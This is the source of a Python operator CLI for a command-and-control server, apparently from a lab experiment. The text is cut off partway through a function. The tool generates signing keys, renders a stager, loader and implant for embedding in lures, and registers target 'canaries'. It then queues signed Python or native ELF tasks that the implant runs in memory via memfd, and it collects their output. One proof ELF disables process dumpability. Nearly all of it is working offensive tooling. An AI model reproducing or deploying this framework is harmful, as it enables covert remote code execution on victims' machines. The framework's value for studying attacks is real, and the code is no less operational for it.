#!/usr/bin/env python3
"""c2ctl - operator CLI for the lab C2, protocol v2. Runs on the lab host only (holds the RSA signing key).

  keygen [--force]                     RSA-3072 key -> keys/c2_priv.pem (600), pub.json
  init                                 create the VPS state dir + server DH key (generated ON the VPS, secret never
                                       leaves it), store its public value in the conf, upload conf.json (path, gate)
  render                               out/{stager.py=loader.py, stage1.json, implant.py, implant.bin}
  push-implant                         upload out/implant.bin to the VPS (the loader accepts only its pinned hash)
  register <canary> [--ttl 12h] [--max 1] [--force]
                                       allow ONE handshake for this canary (K_c generated on the VPS)
  unregister <canary>
  list                                 registrations, sessions, alerts
  queue <canary> (--py FILE | --elf FILE [--arg A]...) [--sid SID] [--ttl 300] [--timeout 60] [--id ID]
                                       sign a task bound to (canary, live session, expiry, nonce) and queue it
  results <canary> [--full]            mirror results to results/c2v2/<canary>/ and print them
  prove <canary> [--wait 600] [--steps abcd]
                                       run the four proofs against the canary's live session, verify each one
                                       locally, write an evidence directory, print VERIFIED/FAILED
  timeline <canary> [-o FILE]          export the server-side timeline (+ matching stage-1 beacons) as JSON
  watch [--interval 10] [--once]       prove every new live session of a registered canary (for unattended trials)
  badtask <canary> {unsigned,tampered,expired,othersession,othertarget,replay,ctflip}
                                       self-test only: queue something the implant must reject

Tasks are signed here with the RSA key and sealed by the server per session. The server never signs anything.
("VPS" in the help text and messages means the server state dir: in the experiments it was on a separate machine.)
Runs inside the c2 container (docker compose exec c2 c2ctl ...). All state lives under $ARTEXPOT_STATE (/state):
keys/ (RSA task-signing key), pub.json, c2conf.json, c2/v2/ (server state), out/ (rendered loader), results/."""
import argparse
import base64
import hashlib
import json
import os
import random
import re
import secrets
import shutil
import subprocess
import sys
import tempfile
import threading
import time

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import render  # noqa: E402
from render import GATE  # noqa: E402

STATE = render.STATE
KEYS = os.path.join(STATE, "keys")
PRIV = os.path.join(KEYS, "c2_priv.pem")
PUB = os.path.join(STATE, "pub.json")
LOCAL = os.path.join(STATE, "results")
# In the experiments the server state lived on a separate VPS and every state operation went over ssh.
# Here the operator CLI and the server share one container, so the same helper scripts run locally.
SSH = ["sh", "-c"]
ID_RX = re.compile(r"[A-Za-z0-9_.-]{1,64}")
DI = bytes.fromhex("3031300d060960864801650304020105000420")


def die(m):
    sys.exit("c2ctl: " + m)


def conf():
    return render.conf()


def cfile():
    return render.conf_path()


def save_conf(c):
    c = {k: v for k, v in c.items() if k != "pub"}
    json.dump(c, open(cfile(), "w"), indent=1)


def v2dir():
    return conf()["rdir"] + "/v2"


def outdir():
    return os.path.join(STATE, conf().get("out", "out"))


def ssh(cmd, data=None):
    r = subprocess.run(SSH + [cmd], input=data, capture_output=True)
    if r.returncode:
        die("state helper failed (%d): %s" % (r.returncode, (r.stderr or b"").decode(errors="replace").strip()[-800:]))
    return r.stdout


# remote helper: every remote action is a small python script run with python3 -I on the VPS.
# stdin = json {"s": script, "a": args}; the script sees A (args), V2 (state dir), ev() (timeline append), out().
_RHDR = r'''
import json, os, sys, time, hashlib, secrets
A = d["a"]
V2 = A["v2"]
def ev(kind, **kw):
    t = time.time()
    rec = dict({"t": round(t, 3), "iso": time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime(t)) + ".%03dZ" % (int(t * 1000) % 1000), "ev": kind}, **kw)
    with open(os.path.join(V2, "timeline.jsonl"), "a") as f:
        f.write(json.dumps(rec) + "\n")
def wj(p, o, mode=0o600):
    os.makedirs(os.path.dirname(p), exist_ok=True)
    t = p + ".%d.tmp" % os.getpid()
    with open(t, "w") as f:
        json.dump(o, f)
    os.chmod(t, mode)
    os.replace(t, p)
def out(o):
    sys.stdout.write(json.dumps(o))
'''


def rpy(script, **args):
    args.setdefault("v2", v2dir())
    env = json.dumps({"s": _RHDR + script, "a": args}).encode()
    o = ssh("python3 -I -c 'import sys,json; d=json.loads(sys.stdin.buffer.read()); exec(d[\"s\"], {\"d\": d, \"__name__\": \"r\"})'", env)
    try:
        return json.loads(o) if o.strip() else None
    except ValueError:
        die("remote output not json: " + o[:300].decode(errors="replace"))


def ttl(s):
    m = re.fullmatch(r"(\d+)([smhd]?)", s)
    if not m:
        raise argparse.ArgumentTypeError("ttl like 600, 10m, 12h, 14d")
    return int(m.group(1)) * {"": 1, "s": 1, "m": 60, "h": 3600, "d": 86400}[m.group(2)]


def canary_arg(s):
    if not re.fullmatch(GATE, s):
        raise argparse.ArgumentTypeError("not a lab canary (must match the hard-coded gate pattern)")
    if not render.client_gate_expected(s):
        raise argparse.ArgumentTypeError("matches the pattern but the client gates refuse it (selftest-* > 128 bytes or only '-')")
    return s


# ------------------------------------------------------------------ crypto (sign: openssl; verify: pure python)
def sign(payload: bytes) -> bytes:
    if not os.path.exists(PRIV):
        die("no private key; run keygen")
    r = subprocess.run(["openssl", "dgst", "-sha256", "-sign", PRIV], input=payload, capture_output=True, check=True)
    return r.stdout


def verify(payload: bytes, sig: bytes) -> bool:
    n = int(json.load(open(PUB))["n"], 16)
    k = (n.bit_length() + 7) // 8
    if len(sig) != k or int.from_bytes(sig, "big") >= n:
        return False
    h = DI + hashlib.sha256(payload).digest()
    return pow(int.from_bytes(sig, "big"), 65537, n).to_bytes(k, "big") == b"\0\1" + b"\xff" * (k - 3 - len(h)) + b"\0" + h


def canon(d):
    return json.dumps(d, separators=(",", ":"), sort_keys=True).encode()


def signed(d):
    p = canon(d)
    s = sign(p)
    if not verify(p, s):
        die("self-verification of a fresh signature failed")
    return p, s


# ------------------------------------------------------------------ setup
def cmd_keygen(a):
    if os.path.exists(PRIV) and not a.force:
        die("key exists (%s); --force to replace (then render + rebuild every lure)" % PRIV)
    os.makedirs(KEYS, mode=0o700, exist_ok=True)
    old = os.umask(0o077)
    try:
        subprocess.run(["openssl", "genpkey", "-algorithm", "RSA", "-pkeyopt", "rsa_keygen_bits:3072",
                        "-pkeyopt", "rsa_keygen_pubexp:65537", "-out", PRIV], check=True, capture_output=True)
    finally:
        os.umask(old)
    txt = subprocess.run(["openssl", "rsa", "-in", PRIV, "-noout", "-modulus"], check=True, capture_output=True, text=True).stdout
    n = txt.strip().split("=", 1)[1].lower()
    json.dump({"n": n, "e": 65537, "bits": 3072, "fp": hashlib.sha256(bytes.fromhex(n)).hexdigest()[:16]}, open(PUB, "w"), indent=1)
    print("key written; signature self-check", verify(b"x", sign(b"x")))


R_INIT = r'''
P = int(A["p"], 16)
for d in ("reg", "sessions", "queue", "delivered", "results"):
    os.makedirs(os.path.join(V2, d), exist_ok=True)
os.chmod(os.path.dirname(V2), 0o700); os.chmod(V2, 0o700)
dp = os.path.join(V2, "dh.json")
if not os.path.exists(dp):
    s = 2 + secrets.randbelow(2 ** 256)
    wj(dp, {"s": "%x" % s, "created": time.time()})
    ev("dh_key_created")
s = int(json.load(open(dp))["s"], 16)
wj(os.path.join(V2, "conf.json"), A["conf"], 0o644)
out({"S": "%0512x" % pow(2, s, P)})
'''


def cmd_init(a):
    c = conf()
    r = rpy(R_INIT, p="%x" % render.MODP2048, conf={"path": c["path"], "gate": GATE, "life": c["life"]})
    if c.get("dh_pub") and c["dh_pub"] != r["S"]:
        print("NOTE: server DH key differs from the one in %s -> lures built before must be rebuilt" % os.path.basename(cfile()))
    c["dh_pub"] = r["S"]
    save_conf(c)
    print("server state %s ready; server DH public value stored in %s (S fp %s)"
          % (v2dir(), os.path.basename(cfile()), hashlib.sha256(bytes.fromhex(r["S"])).hexdigest()[:16]))


def cmd_render(a):
    c = conf()
    d, nl, ni = render.write_out(None, c)
    imp = open(os.path.join(d, "implant.bin"), "rb").read()
    print("%s: loader %d B (=stager.py, embedded in lures), implant %d B (sha256 %s, pinned in the loader)"
          % (d, nl, ni, hashlib.sha256(imp).hexdigest()[:16]))


R_PUSHIMP = r'''
import base64
b = base64.b64decode(A["bin"])
p = os.path.join(V2, "implant.bin")
with open(p + ".tmp", "wb") as f:
    f.write(b)
os.replace(p + ".tmp", p)
ev("implant_pushed", bytes=len(b), sha256=hashlib.sha256(b).hexdigest())
out({"ok": 1})
'''


def cmd_push_implant(a):
    b = open(os.path.join(outdir(), "implant.bin"), "rb").read()
    rpy(R_PUSHIMP, bin=base64.b64encode(b).decode())
    print("implant.bin pushed (%d B, sha256 %s)" % (len(b), hashlib.sha256(b).hexdigest()[:16]))


# ------------------------------------------------------------------ registration
R_REG = r'''
p = os.path.join(V2, "reg", A["c"] + ".json")
if os.path.exists(p) and not A["force"]:
    r = json.load(open(p)); r.pop("kc", None); out({"exists": r}); sys.exit(0)
now = time.time()
r = {"canary": A["c"], "kc": secrets.token_hex(32), "created": round(now, 3), "na": round(now + A["ttl"], 3), "max": A["max"], "used": 0, "sids": []}
wj(p, r)
ev("registered", canary=A["c"], na=r["na"], max=A["max"], by="c2ctl")
r.pop("kc"); out({"ok": r})
'''


def register(canary, ttl_s=12 * 3600, mx=1, force=False):
    return rpy(R_REG, c=canary, ttl=ttl_s, max=mx, force=force)


def cmd_register(a):
    r = register(a.canary, a.ttl, a.max, a.force)
    if "exists" in r:
        die("%s already registered (used %s/%s, sids %s); --force replaces it (new K_c, counter reset)"
            % (a.canary, r["exists"]["used"], r["exists"]["max"], r["exists"]["sids"]))
    print("registered %s (one handshake%s, until %s)" % (a.canary, "" if a.max == 1 else "s: %d" % a.max,
                                                         time.strftime("%Y-%m-%dT%H:%MZ", time.gmtime(r["ok"]["na"]))))


R_UNREG = r'''
p = os.path.join(V2, "reg", A["c"] + ".json")
ok = os.path.exists(p)
if ok:
    os.unlink(p); ev("unregistered", canary=A["c"])
out({"ok": ok})
'''


def cmd_unregister(a):
    print("unregistered" if rpy(R_UNREG, c=a.canary)["ok"] else "was not registered", a.canary)


R_LIST = r'''
o = {"reg": {}, "sessions": [], "alerts": [], "now": time.time()}
for n in sorted(os.listdir(os.path.join(V2, "reg"))):
    if n.endswith(".json"):
        try:
            r = json.load(open(os.path.join(V2, "reg", n))); r.pop("kc", None); o["reg"][r["canary"]] = r
        except Exception: pass
for n in sorted(os.listdir(os.path.join(V2, "sessions"))):
    if n.endswith(".json"):
        try:
            s = json.load(open(os.path.join(V2, "sessions", n)))
        except Exception: continue
        if A.get("c") and s.get("canary") != A["c"]: continue
        qd = os.path.join(V2, "queue", s["sid"]); rd = os.path.join(V2, "results", s["canary"], s["sid"])
        s["queued"] = sorted(os.listdir(qd)) if os.path.isdir(qd) else []
        s["results"] = sorted(os.listdir(rd)) if os.path.isdir(rd) else []
        o["sessions"].append(s)
try:
    for l in open(os.path.join(V2, "alerts.jsonl")):
        j = json.loads(l)
        if not A.get("c") or j.get("canary") == A["c"]: o["alerts"].append(j)
except OSError: pass
o["alerts"] = o["alerts"][-50:]
out(o)
'''


def sessions(canary=None):
    return rpy(R_LIST, c=canary)


def cmd_list(a):
    j = sessions()
    now = j["now"]
    print("registrations:")
    for c, r in j["reg"].items():
        print("  %-34s used %d/%d  until %s%s  sids %s" % (c, r["used"], r["max"], time.strftime("%m-%dT%H:%MZ", time.gmtime(r["na"])),
                                                         " EXPIRED" if r["na"] < now else "", ",".join(x[:8] for x in r["sids"]) or "-"))
    print("\nsessions:")
    for s in j["sessions"]:
        print("  %s %-30s hs %s %s tok=%s pid=%s results=%d queued=%d" % (
            s["sid"][:12], s["canary"], time.strftime("%H:%M:%SZ", time.gmtime(s["hs_t"])),
            "LIVE" if s["end"] > now else "ended", s.get("tok"), s.get("pid"), len(s["results"]), len(s["queued"])))
    print("\nalerts (last %d):" % len(j["alerts"]))
    for e in j["alerts"]:
        print("  %s %-16s %-20s %s src=%s" % (e["iso"], e["ev"], e.get("why", ""), e.get("canary", ""), e.get("src")))


# ------------------------------------------------------------------ tasks
R_QUEUE = r'''
q = os.path.join(V2, "queue", A["sid"])
os.makedirs(q, exist_ok=True)
for name, blob in A["items"]:
    t = os.path.join(q, "." + name + ".tmp")
    with open(t, "w") as f:
        f.write(blob)
    os.replace(t, os.path.join(q, name + ".json"))
    j = json.loads(blob)
    ev("queued", authed=True, sid=A["sid"], canary=A["c"], id=j["id"], file=name + ".json", payload_sha256=j["sha"], bytes=len(blob), by="c2ctl")
if A.get("flip"):
    open(os.path.join(q, ".ctflip"), "w").close()
    ev("queued_ctflip", sid=A["sid"], canary=A["c"], by="c2ctl")
out({"ok": 1, "t": time.time()})
'''


def task_payload(canary, sid, kind, body, timeout=60, ttl_s=300, tid=None, nonce=None, args=None):
    tid = tid or "t%s-%s" % (time.strftime("%H%M%S", time.gmtime()), secrets.token_hex(3))
    assert ID_RX.fullmatch(tid)
    return {"v": 2, "id": tid, "can": canary, "sid": sid, "na": int(time.time()) + ttl_s, "nonce": nonce or secrets.token_hex(16),
            "k": kind, "b": body, "to": int(timeout), "args": args or [], "ts": round(time.time(), 3)}


def blob(p, s, name=None):
    j = json.loads(p)
    return json.dumps({"id": j["id"], "sha": hashlib.sha256(p).hexdigest(), "p": base64.b64encode(p).decode(),
                       "s": base64.b64encode(s).decode()})


def upload(canary, sid, items, flip=False):
    return rpy(R_QUEUE, c=canary, sid=sid, items=items, flip=flip)


def live_session(canary, sid=None, wait=0):
    t_end = time.time() + wait
    while True:
        j = sessions(canary)
        live = [s for s in j["sessions"] if s["end"] > j["now"] + 30 and (not sid or s["sid"].startswith(sid))]
        if live:
            return sorted(live, key=lambda s: s["hs_t"])[0], j
        if time.time() >= t_end:
            return None, j
        time.sleep(5)


def cmd_queue(a):
    s, _ = live_session(a.canary, a.sid)
    if not s:
        die("no live session for %s" % a.canary)
    if a.py:
        kind, body = "py", open(a.py).read()
    else:
        kind, body = "elf", base64.b64encode(open(a.elf, "rb").read()).decode()
    d = task_payload(a.canary, s["sid"], kind, body, a.timeout, a.ttl, a.id, args=a.arg)
    p, sg = signed(d)
    upload(a.canary, s["sid"], [(d["id"], blob(p, sg))])
    print("queued %s (%s, %d B) for session %s of %s" % (d["id"], kind, len(p), s["sid"][:12], a.canary))


R_RES = r'''
o = {}
base = os.path.join(V2, "results", A["c"])
for sid in (sorted(os.listdir(base)) if os.path.isdir(base) else []):
    for n in sorted(os.listdir(os.path.join(base, sid))):
        if A.get("sid") and sid != A["sid"]: continue
        if A.get("id") and n not in (A["id"] + ".json", A["id"] + ".rej.json"): continue
        try: o[sid + "/" + n] = json.load(open(os.path.join(base, sid, n)))
        except Exception: pass
out(o)
'''


def fetch_results(canary, sid=None, tid=None):
    return rpy(R_RES, c=canary, sid=sid, id=tid) or {}


def cmd_results(a):
    res = fetch_results(a.canary)
    d = os.path.join(LOCAL, a.canary, "results")
    os.makedirs(d, exist_ok=True)
    for k, r in sorted(res.items(), key=lambda kv: kv[1].get("t_recv", 0)):
        json.dump(r, open(os.path.join(d, k.replace("/", "_")), "w"), indent=1)
        if "why" in r:
            print("== %s %s %-28s REJECTED by implant: %s" % (r["ts"], r["sid"][:8], r["id"], r["why"]))
            continue
        print("== %s %s %-28s kind=%s rc=%s dt=%ss" % (r["ts"], r["sid"][:8], r["id"], r.get("k"), r.get("rc"), r.get("dt")))
        lines = r.get("o", "").splitlines()
        print("\n".join(lines if a.full else [l[:300] for l in lines[:40]]))
    print("(%d records, mirrored to %s)" % (len(res), os.path.abspath(d)))


def run_task(canary, sid, d, wait_extra=90, items_extra=None):
    """sign + queue one task, wait for its result/rejection; returns (payload bytes, sig, result record)"""
    p, s = signed(d)
    t_q = upload(canary, sid, [(d["id"], blob(p, s))] + (items_extra or []))["t"]
    t_end = time.time() + d["to"] + wait_extra
    while time.time() < t_end:
        time.sleep(1.5)
        r = fetch_results(canary, sid, d["id"])
        if r:
            return p, s, list(r.values())[0], t_q
    return p, s, None, t_q


# ------------------------------------------------------------------ prove
PY_A = '''import hashlib, os, sys
NONCE = %r
h = bytes.fromhex(NONCE)
for _ in range(%d):
    h = hashlib.sha256(h).digest()
u = os.uname()
print("PYPROOF", NONCE, h.hex(), "pid=%%d" %% os.getpid(), "uid=%%d" %% os.getuid(), "node=" + u.nodename, "py=" + sys.version.split()[0])
'''
PY_A_ROUNDS = 200000

ELF_C = r'''/* c2ctl prove (b): freshly compiled static ELF, nonce baked in. Raw syscalls only; read-only. */
typedef unsigned char u8; typedef unsigned int u32; typedef unsigned long u64;
static long sc(long n, long a, long b, long c) { long r; __asm__ volatile("syscall" : "=a"(r) : "a"(n), "D"(a), "S"(b), "d"(c) : "rcx", "r11", "memory"); return r; }
void *memset(void *d, int v, u64 n) { volatile u8 *p = d; while (n--) *p++ = (u8)v; return d; }
void *memcpy(void *d, const void *s, u64 n) { volatile u8 *p = d; const u8 *q = s; while (n--) *p++ = *q++; return d; }
static const u8 NONCE[32] = {__NONCE__};
static const char TAG[] = "artex-c2v2-elf-proof";
static const u32 K[64] = {
0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,
0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,
0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,
0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2};
#define R(x, n) (((x) >> (n)) | ((x) << (32 - (n))))
static void blk(u32 *s, const u8 *p) {
	u32 w[64], a, b, c, d, e, f, g, h, t1, t2; int i;
	for (i = 0; i < 16; i++) w[i] = (u32)p[4*i] << 24 | (u32)p[4*i+1] << 16 | (u32)p[4*i+2] << 8 | p[4*i+3];
	for (; i < 64; i++) w[i] = w[i-16] + (R(w[i-15],7) ^ R(w[i-15],18) ^ (w[i-15] >> 3)) + w[i-7] + (R(w[i-2],17) ^ R(w[i-2],19) ^ (w[i-2] >> 10));
	a = s[0], b = s[1], c = s[2], d = s[3], e = s[4], f = s[5], g = s[6], h = s[7];
	for (i = 0; i < 64; i++) {
		t1 = h + (R(e,6) ^ R(e,11) ^ R(e,25)) + ((e & f) ^ (~e & g)) + K[i] + w[i];
		t2 = (R(a,2) ^ R(a,13) ^ R(a,22)) + ((a & b) ^ (a & c) ^ (b & c));
		h = g, g = f, f = e, e = d + t1, d = c, c = b, b = a, a = t1 + t2;
	}
	s[0] += a, s[1] += b, s[2] += c, s[3] += d, s[4] += e, s[5] += f, s[6] += g, s[7] += h;
}
static void sha(const u8 *m, u64 n, u8 *out) {
	u32 s[8] = {0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19};
	u8 b[128]; u64 i, l = n; int j;
	while (l >= 64) { blk(s, m); m += 64; l -= 64; }
	for (i = 0; i < 128; i++) b[i] = 0;
	for (i = 0; i < l; i++) b[i] = m[i];
	b[l] = 0x80;
	u64 tot = (l + 9 <= 64) ? 64 : 128, bits = n * 8;
	for (j = 0; j < 8; j++) b[tot - 1 - j] = (u8)(bits >> (8 * j));
	blk(s, b); if (tot == 128) blk(s, b + 64);
	for (j = 0; j < 8; j++) out[4*j] = s[j] >> 24, out[4*j+1] = s[j] >> 16, out[4*j+2] = s[j] >> 8, out[4*j+3] = s[j];
}
static char ob[1024]; static u64 on;
static void put(const char *s) { while (*s && on < sizeof(ob) - 1) ob[on++] = *s++; }
static void hex(const u8 *b, int n) { static const char x[] = "0123456789abcdef"; for (int i = 0; i < n; i++) { ob[on++] = x[b[i] >> 4]; ob[on++] = x[b[i] & 15]; } }
static void num(long v) { char t[24]; int n = 0; if (v < 0) { ob[on++] = '-'; v = -v; } do t[n++] = '0' + v % 10, v /= 10; while (v); while (n) ob[on++] = t[--n]; }
__asm__(".text\n.global _start\n_start:\n xor %rbp,%rbp\n mov %rsp,%rdi\n and $-16,%rsp\n call cmain\n mov %eax,%edi\n mov $231,%eax\n syscall\n hlt\n");
int cmain(long *sp) {
	u8 m[64], d[32]; char exe[256], un[390]; long n, dm;
	(void)sp;
	sc(157, 4, 0, 0);                       /* prctl(PR_SET_DUMPABLE, 0): no /proc/<pid>/{mem,exe,fd} for others */
	dm = sc(157, 3, 0, 0);                  /* PR_GET_DUMPABLE */
	for (int i = 0; i < 32; i++) m[i] = NONCE[i];
	for (int i = 0; i < 20; i++) m[32 + i] = (u8)TAG[i];
	sha(m, 52, d);
	n = sc(89, (long)"/proc/self/exe", (long)exe, 255); exe[n > 0 ? n : 0] = 0;
	for (int i = 0; i < 390; i++) un[i] = 0;
	sc(63, (long)un, 0, 0);
	put("ELFPROOF nonce="); hex(NONCE, 32); put(" sha256="); hex(d, 32);
	put(" pid="); num(sc(39, 0, 0, 0)); put(" dumpable="); num(dm); put(" exe="); put(exe); put(" node="); put(un + 65); put("\n");
	sc(1, 1, (long)ob, (long)on);
	return 0;
}
'''


def build_elf(nonce_hex, wd):
    src = ELF_C.replace("__NONCE__", ",".join("0x%02x" % b for b in bytes.fromhex(nonce_hex)))
    open(os.path.join(wd, "elfproof.c"), "w").write(src)
    r = subprocess.run(["sh", "-c",
                        "gcc -std=gnu11 -Os -static -nostdlib -fno-pie -no-pie -ffreestanding -fno-builtin -fno-stack-protector "
                        "-fno-tree-loop-distribute-patterns -fno-asynchronous-unwind-tables -fno-ident -Wall -Wno-unused-function "
                        "-Wl,--build-id=none -Wl,-z,noexecstack -o elfproof elfproof.c && strip -s -R .comment elfproof"],
                       cwd=wd, capture_output=True, text=True)
    if r.returncode:
        die("ELF build failed: " + r.stderr[-1500:])
    return open(os.path.join(wd, "elfproof"), "rb").read(), src


PY_C1 = '''import json
NONCE = %r
d = {}
for l in open("/proc/self/status"):
    k, _, v = l.partition(":")
    if k in ("Pid", "PPid", "Tgid", "Threads", "VmRSS", "voluntary_ctxt_switches", "nonvoluntary_ctxt_switches"):
        d[k] = v.strip()
print("STEP1", NONCE, json.dumps(d, sort_keys=True))
'''
PY_C2 = '''import hashlib
NONCE = %r
PID, VMRSS, VCS = %r, %r, %r        # values the C2 operator received from step 1, inserted into this code afterwards
cur = [l.split(":", 1)[1].strip() for l in open("/proc/self/status") if l.startswith("Pid:")][0]
print("STEP2", NONCE, hashlib.sha256(("%%s|%%s|%%s|%%s" %% (NONCE, PID, VMRSS, VCS)).encode()).hexdigest(), "same_pid=%%s" %% (cur == PID))
'''
BIG_M = (1 << 61) - 1


def gen_big(nonce_hex, target):
    R = random.Random(nonce_hex)
    head = "import hashlib\nNONCE = %r\nM = (1 << 61) - 1\n" % nonce_hex
    parts, consts, size = [head], [], len(head)
    while size < target:
        a, b, r = R.randrange(1, BIG_M), R.randrange(BIG_M), R.getrandbits(61)
        s = "def f%d(x):\n    return ((x ^ %#x) * %#x + %#x) %% M\n" % (len(consts), r, a, b)
        consts.append((a, b, r))
        parts.append(s)
        size += len(s)
    parts.append("F = [globals()['f%%d' %% i] for i in range(%d)]\nx = int(NONCE, 16) %% M\nfor f in F:\n    x = f(x)\n"
                 "print('BIGPROOF', NONCE, len(F), x, hashlib.sha256(str(x).encode()).hexdigest())\n" % len(consts))
    x = int(nonce_hex, 16) % BIG_M
    for a, b, r in consts:
        x = ((x ^ r) * a + b) % BIG_M
    return "".join(parts), len(consts), x


def _check(name, ok, **kw):
    return dict({"step": name, "ok": bool(ok)}, **kw)


def vps_clock():
    t0 = time.time()
    r = rpy("out({'t': time.time()})")
    t1 = time.time()
    return round(r["t"] - (t0 + t1) / 2, 3)


def prove(canary, wait=600, steps="abcd", sid=None, quiet=False):
    say = (lambda *x: None) if quiet else print
    s, j = live_session(canary, sid, wait)
    if not s:
        say("no live session for %s (registered: %s)" % (canary, canary in j["reg"]))
        return None, False
    sid = s["sid"]
    stamp = time.strftime("%Y%m%dT%H%M%SZ", time.gmtime())
    ed = os.path.abspath(os.path.join(LOCAL, canary, "prove-%s-%s" % (stamp, sid[:8])))
    os.makedirs(os.path.join(ed, "tasks"), exist_ok=True)
    skew = vps_clock()
    say("session %s of %s: handshake %s from %s, launcher pid %s; clock skew server-local %+.3fs" % (
        sid[:12], canary, time.strftime("%H:%M:%SZ", time.gmtime(s["hs_t"])), s.get("src"), s.get("pid"), skew))
    checks, tasks = [], []

    def go(step, d, tag):
        p, sg, r, t_q = run_task(canary, sid, d)
        base = os.path.join(ed, "tasks", tag)
        open(base + ".payload.json", "wb").write(p)
        open(base + ".sig", "wb").write(sg)
        json.dump(r, open(base + ".result.json", "w"), indent=1)
        tasks.append({"step": step, "id": d["id"], "nonce": d["nonce"], "kind": d["k"], "payload_sha256": hashlib.sha256(p).hexdigest(),
                      "payload_bytes": len(p), "created_local": d["ts"], "queued_vps": t_q, "file": tag})
        if r is None:
            return None, "no result"
        if "why" in r:
            return None, "rejected: " + r["why"]
        if r.get("h") != hashlib.sha256(p).hexdigest():
            return None, "result is for a different payload"
        return r, None

    if "a" in steps:
        n = secrets.token_hex(32)
        d = task_payload(canary, sid, "py", PY_A % (n, PY_A_ROUNDS), 60, nonce=n, tid="prove-a-" + n[:8])
        r, err = go("a", d, "a-python")
        h = bytes.fromhex(n)
        for _ in range(PY_A_ROUNDS):
            h = hashlib.sha256(h).digest()
        line = (r or {}).get("o", "").strip()
        ok = not err and line.split()[:3] == ["PYPROOF", n, h.hex()]
        checks.append(_check("a-python-nonce", ok, err=err, expected=h.hex(), output=line[:400]))
        say("(a) python nonce proof:", "OK" if ok else "FAIL %s" % (err or line[:200]))
    if "b" in steps:
        n = secrets.token_hex(32)
        wd = tempfile.mkdtemp(prefix="c2elf.")
        try:
            elf, csrc = build_elf(n, wd)
        finally:
            shutil.copy(os.path.join(wd, "elfproof.c"), os.path.join(ed, "tasks", "b-elf.c"))
            if os.path.exists(os.path.join(wd, "elfproof")):
                shutil.copy(os.path.join(wd, "elfproof"), os.path.join(ed, "tasks", "b-elf.bin"))
            shutil.rmtree(wd, ignore_errors=True)
        d = task_payload(canary, sid, "elf", base64.b64encode(elf).decode(), 30, nonce=n, tid="prove-b-" + n[:8])
        r, err = go("b", d, "b-elf")
        exp = hashlib.sha256(bytes.fromhex(n) + b"artex-c2v2-elf-proof").hexdigest()
        line = (r or {}).get("o", "").strip()
        f = dict(x.split("=", 1) for x in line.split()[1:] if "=" in x)
        ok = (not err and line.startswith("ELFPROOF") and f.get("nonce") == n and f.get("sha256") == exp
              and f.get("exe", "").startswith("/memfd:") and (r.get("x") or {}).get("elf_sha256") == hashlib.sha256(elf).hexdigest())
        checks.append(_check("b-native-elf-memfd", ok, err=err, expected_sha256=exp, elf_sha256=hashlib.sha256(elf).hexdigest(),
                             elf_bytes=len(elf), output=line[:400], implant_info=(r or {}).get("x")))
        say("(b) native ELF via memfd:", "OK" if ok else "FAIL %s" % (err or line[:200]), "(%d B, exe=%s)" % (len(elf), f.get("exe")))
    if "c" in steps:
        n1 = secrets.token_hex(16)
        d = task_payload(canary, sid, "py", PY_C1 % n1, 30, nonce=n1, tid="prove-c1-" + n1[:8])
        r1, err = go("c1", d, "c1-status")
        st, ok1 = {}, False
        try:
            l1 = r1["o"].strip().split(" ", 2)
            ok1 = l1[:2] == ["STEP1", n1]
            st = json.loads(l1[2])
        except Exception:
            err = err or "step 1 output unparsable"
        if ok1 and all(k in st for k in ("Pid", "VmRSS", "voluntary_ctxt_switches")):
            n2 = secrets.token_hex(16)
            code2 = PY_C2 % (n2, st["Pid"], st["VmRSS"], st["voluntary_ctxt_switches"])
            d2 = task_payload(canary, sid, "py", code2, 30, nonce=n2, tid="prove-c2-" + n2[:8])
            t_gen = time.time()
            r2, err2 = go("c2", d2, "c2-adaptive")
            exp = hashlib.sha256(("%s|%s|%s|%s" % (n2, st["Pid"], st["VmRSS"], st["voluntary_ctxt_switches"])).encode()).hexdigest()
            line = (r2 or {}).get("o", "").strip()
            ok = not err2 and line.split() == ["STEP2", n2, exp, "same_pid=True"] and t_gen + skew > r1["t_recv"]
            checks.append(_check("c-adaptive-two-step", ok, err=err2, step1_status=st, step1_result_received_vps=r1["t_recv"],
                                 step2_generated_local=round(t_gen, 3), expected=exp, output=line[:400]))
        else:
            checks.append(_check("c-adaptive-two-step", False, err=err or "step 1 failed", output=(r1 or {}).get("o", "")[:400]))
        say("(c) adaptive two-step:", "OK" if checks[-1]["ok"] else "FAIL %s" % checks[-1].get("err"))
    if "d" in steps:
        n = secrets.token_hex(16)
        src, nf, x = gen_big(n, 1_500_000)
        d = task_payload(canary, sid, "py", src, 180, nonce=n, tid="prove-d-" + n[:8])
        r, err = go("d", d, "d-large")
        line = (r or {}).get("o", "").strip()
        ok = not err and line.split() == ["BIGPROOF", n, str(nf), str(x), hashlib.sha256(str(x).encode()).hexdigest()]
        checks.append(_check("d-large-program", ok, err=err, source_bytes=len(src), functions=nf, expected=x, output=line[:400],
                             dt=(r or {}).get("dt")))
        say("(d) large program (%d B source, %d functions):" % (len(src), nf), "OK" if ok else "FAIL %s" % (err or line[:200]))
    # server-side timeline: ordering + authentication of every delivery/result
    tl = export_timeline(canary)
    json.dump(tl, open(os.path.join(ed, "timeline.json"), "w"), indent=1)
    evs = [e for e in tl["events"] if e.get("sid") == sid]
    hs = [e for e in evs if e["ev"] == "hs_ok"]
    order = []
    for t in tasks:
        q = [e for e in evs if e["ev"] == "queued" and e.get("id") == t["id"]]
